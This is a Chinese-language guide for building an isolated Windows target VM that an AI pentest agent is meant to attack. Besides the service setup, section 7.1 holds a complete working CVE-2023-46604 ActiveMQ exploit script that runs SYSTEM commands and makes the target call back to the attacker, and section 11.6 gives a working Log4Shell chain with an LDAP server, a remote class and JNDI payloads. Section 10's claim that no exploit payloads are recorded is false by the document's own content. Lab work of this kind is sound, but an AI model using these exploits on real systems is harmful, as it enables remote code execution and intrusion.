# Windows 靶机服务部署指南

版本：v0.2  
日期：2026-07-01  
适用环境：Windows Server 2022 `WIN-TARGET-01`，当前 NAT IP `192.168.78.130`

## 1. 本阶段目标

先构建一个真实但可控的 Windows 攻击面，方便后续 Agent 的 harness/loop 工程持续测试。第一轮不堆太多第三方服务，避免端口冲突和状态混乱。

推荐服务面：

| 角色 | 服务 | 端口 | 目的 |
| --- | --- | --- | --- |
| 主漏洞服务 | Apache ActiveMQ Classic `5.18.2` | `61616`, `8161` | 明确、高危、真实历史漏洞样例 |
| 基础 Web 面 | IIS | `80` | 让 Agent 有普通 Web 服务可识别 |
| Windows 面 | SMB | `445` | Windows 主机指纹与共享枚举 |
| 远程管理面 | RDP | `3389` | 授权凭据后的连通性验证 |
| 远程管理面 | WinRM | `5985` | 后续凭据验证和受控管理通道 |

Jenkins、Tomcat 暂缓到第二轮。需要更复杂 Web 攻击面时再加，端口建议使用 `8081`、`8082`，避免与 ActiveMQ Web Console 混淆。

## 2. 部署前确认

在 VMware 中先创建快照：

- Kali：`kali-agent-ready`
- Windows：`windows-base-clean`

在 Windows 管理员 PowerShell 中确认基础状态：

```powershell
hostname
ipconfig
Get-ComputerInfo | Select-Object WindowsProductName,WindowsVersion,OsBuildNumber
Get-NetFirewallProfile | Select-Object Name,Enabled
```

当前 `192.168.78.130` 是本轮直接目标模式的样例目标，不是 Agent 的固定目标。后续 Agent 还会支持授权范围发现、候选评分和用户确认。若本轮 Windows IP 变化，先更新 `configs/lab.example.yaml` 与 `lab/target-manifest.yaml`，保证当前靶机实例仍能被配置或参数准确引用。

## 3. 安装 IIS

在 Windows 管理员 PowerShell 执行：

```powershell
Install-WindowsFeature -Name Web-Server -IncludeManagementTools
Set-Content -Path C:\inetpub\wwwroot\index.html -Value "WIN-TARGET-01 IIS baseline page"
New-NetFirewallRule -DisplayName "Lab IIS HTTP 80" -Direction Inbound -Action Allow -Protocol TCP -LocalPort 80 -Profile Any
```

本机验证：

```powershell
Invoke-WebRequest http://127.0.0.1/ -UseBasicParsing
Get-NetTCPConnection -LocalPort 80 -State Listen
```

Kali 低风险验证：

```bash
curl -i http://192.168.78.130/
nmap -p 80 -sV 192.168.78.130
```

## 4. 启用 RDP

在 Windows 管理员 PowerShell 执行：

```powershell
# 1. 确认允许远程桌面
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name fDenyTSConnections -Value 0

# 2. 启动远程桌面服务
Set-Service -Name TermService -StartupType Automatic
Start-Service -Name TermService

# 3. 优先按规则名启用，避免中英文 DisplayGroup 问题
Enable-NetFirewallRule -Name "RemoteDesktop-UserMode-In-TCP"
Enable-NetFirewallRule -Name "RemoteDesktop-UserMode-In-UDP"

# 验证
Get-Service TermService
Get-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name fDenyTSConnections
Get-NetTCPConnection -LocalPort 3389 -State Listen
```

Kali 验证：

```bash
nmap -p 3389 -sV 192.168.78.130
```

## 5. 启用 WinRM

在 Windows 管理员 PowerShell 执行：

```powershell
Enable-PSRemoting -Force
Set-Service WinRM -StartupType Automatic
Start-Service WinRM
New-NetFirewallRule -DisplayName "Lab WinRM 5985" -Direction Inbound -Action Allow -Protocol TCP -LocalPort 5985 -Profile Any
winrm enumerate winrm/config/listener
```

Kali 验证：

```bash
nmap -p 5985 -sV 192.168.78.130
```

不要把 Windows 管理员密码写入仓库。后续需要凭据时使用本地 `.env` 或运行时输入。

## 6. 准备 ActiveMQ 依赖

ActiveMQ Classic `5.18.2` 需要 Java `11+`。推荐安装 Temurin/OpenJDK 17 x64。若 Windows 靶机无法顺利下载，可在宿主机下载后复制到靶机。

安装后验证：

```powershell
java -version
where.exe java
```

如果 `java` 不在 PATH，设置 `JAVA_HOME` 后重新打开 PowerShell：

```powershell
[Environment]::SetEnvironmentVariable("JAVA_HOME", "C:\Program Files\Eclipse Adoptium\jdk-17", "Machine")
[Environment]::SetEnvironmentVariable("Path", $env:Path + ";%JAVA_HOME%\bin", "Machine")
```

具体目录以实际安装路径为准。

## 7. 安装 ActiveMQ Classic 5.18.2

在 Windows 管理员 PowerShell 执行：

```powershell
New-Item -ItemType Directory -Force C:\LabTools | Out-Null
Invoke-WebRequest -Uri "https://archive.apache.org/dist/activemq/5.18.2/apache-activemq-5.18.2-bin.zip" -OutFile "C:\LabTools\apache-activemq-5.18.2-bin.zip"
Invoke-WebRequest -Uri "https://archive.apache.org/dist/activemq/5.18.2/apache-activemq-5.18.2-bin.zip.sha512" -OutFile "C:\LabTools\apache-activemq-5.18.2-bin.zip.sha512"
Get-FileHash "C:\LabTools\apache-activemq-5.18.2-bin.zip" -Algorithm SHA512
Get-Content "C:\LabTools\apache-activemq-5.18.2-bin.zip.sha512"
Expand-Archive -Force "C:\LabTools\apache-activemq-5.18.2-bin.zip" -DestinationPath "C:\LabTools"
[Environment]::SetEnvironmentVariable("ACTIVEMQ_HOME", "C:\LabTools\apache-activemq-5.18.2", "Machine")
```

启动方式优先用控制台，便于观察日志：

```powershell
cd C:\LabTools\apache-activemq-5.18.2
.\bin\activemq.bat start
```

如果需要作为 Windows 服务运行：

```powershell
cd C:\LabTools\apache-activemq-5.18.2\bin\win64
.\InstallService.bat
Start-Service ActiveMQ

Restart-Service ActiveMQ -Force
```

开放实验端口：

```powershell
New-NetFirewallRule -DisplayName "Lab ActiveMQ OpenWire 61616" -Direction Inbound -Action Allow -Protocol TCP -LocalPort 61616 -Profile Any
New-NetFirewallRule -DisplayName "Lab ActiveMQ Web 8161" -Direction Inbound -Action Allow -Protocol TCP -LocalPort 8161 -Profile Any
Get-NetTCPConnection -LocalPort 61616 -State Listen
Get-NetTCPConnection -LocalPort 8161 -State Listen
```

如果 Kali 无法访问 `8161`，检查 `C:\LabTools\apache-activemq-5.18.2\conf\jetty.xml` 是否只绑定了 localhost。实验网络中可改为监听 `0.0.0.0`，改完重启 ActiveMQ。

Kali 低风险验证：

```bash
nmap -p 61616,8161 -sV 192.168.78.130
curl -i http://192.168.78.130:8161/
```

Web Console 默认账号通常为 `admin/admin`。这只用于实验记录，不要复用真实密码。

### 7.1 手工复现利用漏洞（CVE-2023-46604）

可以，既然 Java/SYSTEM 基线能输出 `nt authority\system`，就说明靶机本身现在允许 Java 启动 `cmd.exe`。Metasploit session 不行就先别追 session 了，直接做自定义 OOB proof，把链路拆清楚：

```
Kali 提供 XML
  -> 给 ActiveMQ 61616 发 OpenWire 触发包
  -> 靶机加载 XML
  -> XML 里的 ProcessBuilder 执行 cmd
  -> cmd 让靶机 curl 回 Kali
```

在 Kali 上新建脚本：

```
nano /tmp/amq46604_oob.py
```

粘贴：

```
#!/usr/bin/env python3
import argparse
import html
import http.server
import socket
import struct
import threading
import time
from urllib.parse import urlparse

seen = []

def build_frame(xml_url: str) -> bytes:
    clazz = b"org.springframework.context.support.ClassPathXmlApplicationContext"
    uri = xml_url.encode()
    data = b""
    data += struct.pack(">B", 31)
    data += struct.pack(">i", 0)
    data += struct.pack(">B", 0)
    data += struct.pack(">i", 0)
    data += struct.pack(">B", 1)
    data += struct.pack(">B", 1) + struct.pack(">H", len(clazz)) + clazz
    data += struct.pack(">B", 1) + struct.pack(">H", len(uri)) + uri
    return struct.pack(">I", len(data)) + data

def make_xml(cmd: str) -> bytes:
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
  <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
    <constructor-arg>
      <list>
        <value>C:\\Windows\\System32\\cmd.exe</value>
        <value>/c</value>
        <value>{html.escape(cmd)}</value>
      </list>
    </constructor-arg>
  </bean>
</beans>
""".encode()

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--rhost", required=True)
    ap.add_argument("--rport", type=int, default=61616)
    ap.add_argument("--lhost", required=True)
    ap.add_argument("--http-port", type=int, default=8000)
    ap.add_argument("--cmd")
    args = ap.parse_args()

    proof_url = f"http://{args.lhost}:{args.http_port}/l4-%COMPUTERNAME%-%USERNAME%"
    cmd = args.cmd or f"C:\\Windows\\System32\\curl.exe {proof_url}"
    xml = make_xml(cmd)

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            seen.append((self.client_address[0], self.path))
            print(f"[http] {self.client_address[0]} GET {self.path}", flush=True)
            if urlparse(self.path).path == "/poc.xml":
                self.send_response(200)
                self.send_header("Content-Type", "application/xml")
                self.send_header("Content-Length", str(len(xml)))
                self.end_headers()
                self.wfile.write(xml)
            else:
                body = b"ok\n"
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

        def log_message(self, fmt, *args):
            return

    srv = http.server.ThreadingHTTPServer(("0.0.0.0", args.http_port), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    xml_url = f"http://{args.lhost}:{args.http_port}/poc.xml"
    print(f"[+] Serving XML: {xml_url}")
    print(f"[+] Command: {cmd}")

    frame = build_frame(xml_url)
    with socket.create_connection((args.rhost, args.rport), timeout=10) as s:
        s.sendall(frame)

    print("[+] Trigger sent; waiting 35s for XML fetch/proof callback...")
    time.sleep(35)

    print("[+] Observed requests:")
    for ip, path in seen:
        print(f"    {ip} {path}")

    srv.shutdown()

if __name__ == "__main__":
    main()
```

运行：

```
python3 /tmp/amq46604_oob.py --rhost 192.168.78.130 --lhost 192.168.78.129
```

看输出分三种情况：

```
[http] 192.168.78.130 GET /poc.xml
[http] 192.168.78.130 GET /l4-WIN-TARGET-01-SYSTEM
```

这就是 L4 成功。

如果只看到：

```
[http] 192.168.78.130 GET /poc.xml
```

说明 XML 被加载了，但 `ProcessBuilder/cmd` 没执行成功，回靶机看 `activemq.log` 最新异常。

如果 `/poc.xml` 都没有，说明 OpenWire 触发包没被正确处理，或者 61616 当前服务状态不对。

成功 L4 后再做 L5，比如停止 ActiveMQ：

```
python3 /tmp/amq46604_oob.py \
  --rhost 192.168.78.130 \
  --lhost 192.168.78.129 \
  --cmd 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "Stop-Service ActiveMQ -Force"'
```

然后 Kali 验证影响：

```
nmap -p 61616,8161 192.168.78.130
```

如果端口从 `open` 变成不可用，就是 L5 的可观测影响。

Metasploit 这里的 `Exploit completed, but no session was created` 对 `cmd/windows/generic` 不奇怪，因为它本来不是 session payload。现在先用这个自定义脚本拿到 `/l4-*` 回连证据，比继续调 meterpreter 更稳。



## 8. SMB 基线

Windows Server 默认通常已监听 `445`。可只保留系统默认行为，作为 Windows 指纹和 SMB 枚举目标。

验证：

```powershell
Get-NetTCPConnection -LocalPort 445 -State Listen
Get-SmbServerConfiguration | Select-Object EnableSMB1Protocol,EnableSMB2Protocol
```

Kali 低风险验证：

```bash
nmap -p 445 -sV 192.168.78.130
smbclient -L //192.168.78.130/ -N
```

如果要给后续凭据验证准备普通共享，可创建只读测试目录，但不要放真实敏感文件。

## 9. 部署后总验证

Kali 上执行：

```bash
nmap -Pn -p 80,445,3389,5985,61616,8161,8080 -sV 192.168.78.130
whatweb http://192.168.78.130/
curl -i http://192.168.78.130:8161/
```

预期开放端口：

```text
80/tcp     IIS
445/tcp    SMB
3389/tcp   RDP
5985/tcp   WinRM
61616/tcp  ActiveMQ OpenWire
8161/tcp   ActiveMQ Web Console
```

部署成功后创建快照：

- Windows：`windows-services-installed`

之后把实际版本、开放端口和验证输出更新到 `lab/target-manifest.yaml` 与 `lab/current-lab-state.md`。

## 10. 安全与边界

- ActiveMQ `5.18.2` 是历史版本，仅用于本地授权靶场。
- 不把该 Windows VM 桥接到公网或办公网络。
- RCE/Crash 验证前必须有 `windows-before-test-run` 快照。
- 本指南只覆盖服务部署和低风险可达性验证，不记录利用载荷或破坏性操作。

## 11. 可选：部署 Log4j2 CVE-2021-44228 靶标

目标是在同一 Windows 靶机上增加一个更直接的 Java Web RCE 实验对象，让 Agent 扫描后能在多个候选攻击面之间选择。建议端口使用 `8080`，避免和 IIS `80`、ActiveMQ Web Console `8161` 混淆。

### 11.1 重要前提

- 只在隔离 NAT/Host-only 实验网络中部署，部署前创建 Windows 快照。
- 经典 Log4Shell RCE 依赖 Log4j `2.14.1` 以及容易演示远程类加载的旧 Java 运行时。建议为这个实验应用单独准备 JDK 8u181 或同类旧版 JDK，不要替换系统全局 Java。
- 如果使用较新的 JDK，Agent 可能只能观察到 JNDI/LDAP/DNS 类回连或 lookup 证据，不一定能达成命令执行。那种结果适合验证 L3/Command Primitive 之前的路径，但不适合测试“容易到 L4/L5”的目标。

### 11.2 准备目录与 Java

在 Windows 管理员 PowerShell 中执行：

```powershell
New-Item -ItemType Directory -Force C:\LabTools\log4shell-lab | Out-Null
New-Item -ItemType Directory -Force C:\LabTools\jdk8-log4shell | Out-Null
```

把旧版 JDK 8 解压到 `C:\LabTools\jdk8-log4shell`，确保存在：

```powershell
C:\LabTools\jdk8-log4shell\bin\java.exe
C:\LabTools\jdk8-log4shell\bin\javac.exe
```

只给当前 PowerShell 设置实验 Java，不改系统全局 PATH：

```powershell
$env:LOG4J_LAB_JAVA_HOME = "C:\LabTools\jdk8-log4shell"
& "$env:LOG4J_LAB_JAVA_HOME\bin\java.exe" -version
```

安装或准备 Maven 后验证：

```powershell
mvn -version
```

如果靶机不能联网，建议在宿主机或 Kali 先下载 Maven 依赖，再复制本地 Maven 仓库到靶机；不要把靶机接入公网。

### 11.3 创建脆弱 Web 应用

在 `C:\LabTools\log4shell-lab` 下创建 `pom.xml`：

```xml
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 https://maven.apache.org/xsd/maven-4.0.0.xsd">
  <modelVersion>4.0.0</modelVersion>
  <groupId>lab.netsec</groupId>
  <artifactId>log4shell-lab</artifactId>
  <version>1.0.0</version>
  <properties>
    <maven.compiler.source>1.8</maven.compiler.source>
    <maven.compiler.target>1.8</maven.compiler.target>
  </properties>
  <dependencies>
    <dependency>
      <groupId>org.apache.logging.log4j</groupId>
      <artifactId>log4j-api</artifactId>
      <version>2.14.1</version>
    </dependency>
    <dependency>
      <groupId>org.apache.logging.log4j</groupId>
      <artifactId>log4j-core</artifactId>
      <version>2.14.1</version>
    </dependency>
  </dependencies>
  <build>
    <plugins>
      <plugin>
        <groupId>org.apache.maven.plugins</groupId>
        <artifactId>maven-shade-plugin</artifactId>
        <version>3.5.3</version>
        <executions>
          <execution>
            <phase>package</phase>
            <goals><goal>shade</goal></goals>
            <configuration>
              <transformers>
                <transformer implementation="org.apache.maven.plugins.shade.resource.ManifestResourceTransformer">
                  <mainClass>lab.Log4ShellLab</mainClass>
                </transformer>
              </transformers>
            </configuration>
          </execution>
        </executions>
      </plugin>
    </plugins>
  </build>
</project>
```

创建源码目录和 `src\main\java\lab\Log4ShellLab.java`：

```powershell
New-Item -ItemType Directory -Force C:\LabTools\log4shell-lab\src\main\java\lab | Out-Null
```

```java
package lab;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;
import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

import java.io.IOException;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.Map;
import java.util.concurrent.Executors;

public class Log4ShellLab {
    private static final Logger log = LogManager.getLogger(Log4ShellLab.class);

    public static void main(String[] args) throws Exception {
        int port = args.length > 0 ? Integer.parseInt(args[0]) : 8080;
        HttpServer server = HttpServer.create(new InetSocketAddress("0.0.0.0", port), 0);
        server.createContext("/", Log4ShellLab::handle);
        server.setExecutor(Executors.newFixedThreadPool(8));
        log.info("log4shell-lab started on 0.0.0.0:{}", port);
        server.start();
    }

    private static void handle(HttpExchange exchange) throws IOException {
        String query = exchange.getRequestURI().getRawQuery();
        String ua = first(exchange.getRequestHeaders(), "User-Agent");
        String lab = first(exchange.getRequestHeaders(), "X-Lab-Input");
        String api = first(exchange.getRequestHeaders(), "X-Api-Version");
        log.info("request path={} query={} ua={} x_lab_input={} x_api_version={}",
                exchange.getRequestURI().getPath(), query, ua, lab, api);
        byte[] body = ("log4shell lab ok\npath=" + exchange.getRequestURI().getPath() + "\n").getBytes(StandardCharsets.UTF_8);
        exchange.getResponseHeaders().add("Content-Type", "text/plain; charset=utf-8");
        exchange.sendResponseHeaders(200, body.length);
        try (OutputStream os = exchange.getResponseBody()) {
            os.write(body);
        }
    }

    private static String first(Map<String, List<String>> headers, String name) {
        List<String> values = headers.get(name);
        return values == null || values.isEmpty() ? "" : values.get(0);
    }
}
```

创建 `src\main\resources\log4j2.xml`：

```powershell
New-Item -ItemType Directory -Force C:\LabTools\log4shell-lab\src\main\resources | Out-Null
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<Configuration status="WARN">
  <Appenders>
    <Console name="Console" target="SYSTEM_OUT">
      <PatternLayout pattern="%d{ISO8601} %-5p %c - %m%n"/>
    </Console>
    <File name="File" fileName="C:/LabTools/log4shell-lab/log4shell-lab.log">
      <PatternLayout pattern="%d{ISO8601} %-5p %c - %m%n"/>
    </File>
  </Appenders>
  <Loggers>
    <Root level="info">
      <AppenderRef ref="Console"/>
      <AppenderRef ref="File"/>
    </Root>
  </Loggers>
</Configuration>
```

构建：

```powershell
cd C:\LabTools\log4shell-lab
mvn -DskipTests package
```

### 11.4 启动服务与防火墙

前台启动，便于先看日志：

```powershell
cd C:\LabTools\log4shell-lab
& "$env:LOG4J_LAB_JAVA_HOME\bin\java.exe" -jar .\target\log4shell-lab-1.0.0.jar 8080
```

另开管理员 PowerShell 放行端口：

```powershell
New-NetFirewallRule -DisplayName "Lab Log4j2 HTTP 8080" -Direction Inbound -Action Allow -Protocol TCP -LocalPort 8080 -Profile Any
Get-NetTCPConnection -LocalPort 8080 -State Listen
```

如果要后台运行，可以把 stdout/stderr 写到文件：

```powershell
Start-Process -FilePath "$env:LOG4J_LAB_JAVA_HOME\bin\java.exe" `
  -ArgumentList "-jar C:\LabTools\log4shell-lab\target\log4shell-lab-1.0.0.jar 8080" `
  -WorkingDirectory "C:\LabTools\log4shell-lab" `
  -RedirectStandardOutput "C:\LabTools\log4shell-lab\stdout.log" `
  -RedirectStandardError "C:\LabTools\log4shell-lab\stderr.log"
```

启动：

```powershell
cd C:\LabTools\log4shell-lab

$java = "C:\LabTools\jdk8-log4shell\bin\java.exe"
$jar = "C:\LabTools\log4shell-lab\target\log4shell-lab-1.0.0.jar"

Get-Process java -ErrorAction SilentlyContinue |
  Where-Object { $_.Path -like "*jdk8-log4shell*" } |
  Stop-Process -Force

& $java `
  "-Dcom.sun.jndi.ldap.object.trustURLCodebase=true" `
  "-Dlog4j2.formatMsgNoLookups=false" `
  -jar $jar 8080
  
Get-CimInstance Win32_Process -Filter "Name='java.exe'" |
  Select-Object ProcessId,CommandLine
```



### 11.5 低风险验证

Windows 本机：

```powershell
Invoke-WebRequest "http://127.0.0.1:8080/?q=hello" -Headers @{"X-Lab-Input"="hello-from-windows"} -UseBasicParsing
Get-Content C:\LabTools\log4shell-lab\log4shell-lab.log -Tail 20
```

Kali：

```bash
curl -i 'http://192.168.78.130:8080/?q=hello-from-kali' -H 'X-Lab-Input: kali-normal-check'
nmap -Pn -p 8080 -sV 192.168.78.130
```

预期结果：

- `8080/tcp` 可从 Kali 访问。
- HTTP 响应包含 `log4shell lab ok`。
- Windows 日志文件记录了来自 Kali 的 query/header。

部署成功后创建快照：

- Windows：`windows-log4shell-lab-ready`

并更新 `lab/target-manifest.yaml` 与 `lab/current-lab-state.md`，记录 `8080/tcp` 是 Log4j2 `2.14.1` 实验 Web 服务。

### 11.6 手工复现漏洞

可以，用最短的 `marshalsec + 远程 class` 路线。你在 Kali 上开 3 个终端。

**Kali 终端 1：准备 payload**

```
mkdir -p /tmp/log4j-calc
cd /tmp/log4j-calc

cat > Exploit.java <<'EOF'
public class Exploit {
  static {
    try {
      Runtime.getRuntime().exec("C:\\Windows\\System32\\calc.exe");
    } catch (Exception e) {
      e.printStackTrace();
    }
  }
}
EOF


javac -source 8 -target 8 Exploit.java
python3 -m http.server 8000 --bind 0.0.0.0
```

**Kali 终端 2：启动 LDAP**

如果你还没有 `marshalsec`：

```
cd /tmp
git clone https://github.com/mbechler/marshalsec.git
cd marshalsec
mvn -DskipTests package
```

启动 LDAP：

```
cd /tmp/marshalsec
java -cp target/marshalsec-*-all.jar marshalsec.jndi.LDAPRefServer "http://192.168.78.129:8000/#Exploit" 1389
```

**Kali 终端 3：触发 Log4j**

```
curl 'http://192.168.78.130:8080/?q=${jndi:ldap://192.168.78.129:1389/Exploit}'
```

或者用 header 触发：

```
curl 'http://192.168.78.130:8080/' \
  -H 'X-Lab-Input: ${jndi:ldap://192.168.78.129:1389/Exploit}'
```

如果成功，靶机上应该弹出计算器。

如果没弹，但 Kali 终端 1 看到：

```
GET /Exploit.class
```

说明 class 已经被靶机拉取，RCE 路径基本通了。若靶机服务是作为 Windows Service 跑在 Session 0，`calc.exe` 可能启动了但不会显示在你的桌面；你现在是手动在 Administrator PowerShell 前台启动 Java，理论上更容易直接弹出来。

## 12. 参考链接

- Apache ActiveMQ CVE-2023-46604 advisory: <https://activemq.apache.org/security-advisories.data/CVE-2023-46604-announcement.txt>
- ActiveMQ Classic 5.18.2 release: <https://activemq.apache.org/components/classic/download/classic-05-18-02>
- Apache archive for 5.18.2: <https://archive.apache.org/dist/activemq/5.18.2/>
- ActiveMQ getting started: <https://activemq.apache.org/components/classic/documentation/getting-started>
- Microsoft IIS installation guidance: <https://learn.microsoft.com/en-us/iis/install/installing-iis-85/installing-iis-85-on-windows-server-2012-r2>
- Microsoft WinRM configuration guidance: <https://learn.microsoft.com/en-us/windows/win32/winrm/installation-and-configuration-for-windows-remote-management>
- Apache Log4j 2 security page: <https://logging.apache.org/log4j/2.x/security.html>
- NVD CVE-2021-44228: <https://nvd.nist.gov/vuln/detail/CVE-2021-44228>
